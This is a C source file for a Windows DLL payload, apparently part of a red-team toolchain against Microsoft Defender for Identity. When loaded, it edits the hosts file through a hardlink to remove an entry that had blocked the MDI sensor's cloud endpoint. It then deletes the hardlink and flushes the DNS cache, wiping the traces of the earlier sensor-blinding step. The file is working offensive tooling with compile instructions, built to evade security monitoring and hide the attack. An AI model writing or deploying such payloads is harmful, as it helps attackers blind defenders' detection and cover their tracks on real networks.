// cleanup_payload.c
// 
// Cleanup payload that removes MDI sensor blocking entry from hosts file
// Only acts if the hardlink file exists - never touches original hosts directly
//
// Compile on Kali: x86_64-w64-mingw32-gcc -shared -o cleanup_payload.dll cleanup_payload.c
//
// This will:
// 1. Check if hardlink exists (C:\Windows\System32\drivers\etc\links)
// 2. If exists, read content and remove the malicious entry
// 3. Delete the hardlink file
// 4. Flush DNS cache to apply changes immediately

#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define HOSTS_LINK "C:\\Windows\\System32\\drivers\\etc\\links"
#define MARKER "redbear96sensorapi.atp.azure.com"

// DNS cache flush function - dynamically loaded from dnsapi.dll
typedef BOOL (WINAPI *DnsFlushResolverCache_t)(VOID);

BOOL FlushDnsCache() {
    HMODULE hDnsApi = LoadLibraryA("dnsapi.dll");
    if (!hDnsApi) return FALSE;
    
    DnsFlushResolverCache_t pDnsFlushResolverCache = 
        (DnsFlushResolverCache_t)GetProcAddress(hDnsApi, "DnsFlushResolverCache");
    
    BOOL result = FALSE;
    if (pDnsFlushResolverCache) {
        result = pDnsFlushResolverCache();
    }
    
    FreeLibrary(hDnsApi);
    return result;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        BOOL modified = FALSE;
        
        // Safety check: Only proceed if hardlink exists
        DWORD attrs = GetFileAttributesA(HOSTS_LINK);
        if (attrs == INVALID_FILE_ATTRIBUTES) {
            // Hardlink doesn't exist, do nothing
            return TRUE;
        }
        
        // Read the entire file
        FILE* f = fopen(HOSTS_LINK, "r");
        if (!f) return TRUE;
        
        // Get file size
        fseek(f, 0, SEEK_END);
        long fileSize = ftell(f);
        fseek(f, 0, SEEK_SET);
        
        if (fileSize <= 0 || fileSize > 1024 * 1024) {  // Max 1MB safety
            fclose(f);
            return TRUE;
        }
        
        // Allocate buffer for content
        char* content = (char*)malloc(fileSize + 1);
        if (!content) {
            fclose(f);
            return TRUE;
        }
        
        // Read content
        size_t bytesRead = fread(content, 1, fileSize, f);
        content[bytesRead] = '\0';
        fclose(f);
        
        // Allocate buffer for cleaned content
        char* cleaned = (char*)malloc(fileSize + 1);
        if (!cleaned) {
            free(content);
            return TRUE;
        }
        cleaned[0] = '\0';
        
        // Process line by line
        char* line = strtok(content, "\n");
        
        while (line != NULL) {
            // Remove \r if present
            size_t len = strlen(line);
            if (len > 0 && line[len-1] == '\r') {
                line[len-1] = '\0';
                len--;
            }
            
            // Check if this line contains the marker
            if (strstr(line, MARKER) != NULL) {
                // Skip this line (remove it)
                modified = TRUE;
            } else if (len > 0) {
                // Keep this line
                strcat(cleaned, line);
                strcat(cleaned, "\r\n");
            }
            
            line = strtok(NULL, "\n");
        }
        
        // Write cleaned content back if modified
        if (modified) {
            f = fopen(HOSTS_LINK, "w");
            if (f) {
                fputs(cleaned, f);
                fclose(f);
            }
        }
        
        free(content);
        free(cleaned);
        
        // Delete the hardlink file
        DeleteFileA(HOSTS_LINK);
        
        // Flush DNS cache to apply changes
        if (modified) {
            FlushDnsCache();
        }
    }
    return TRUE;
}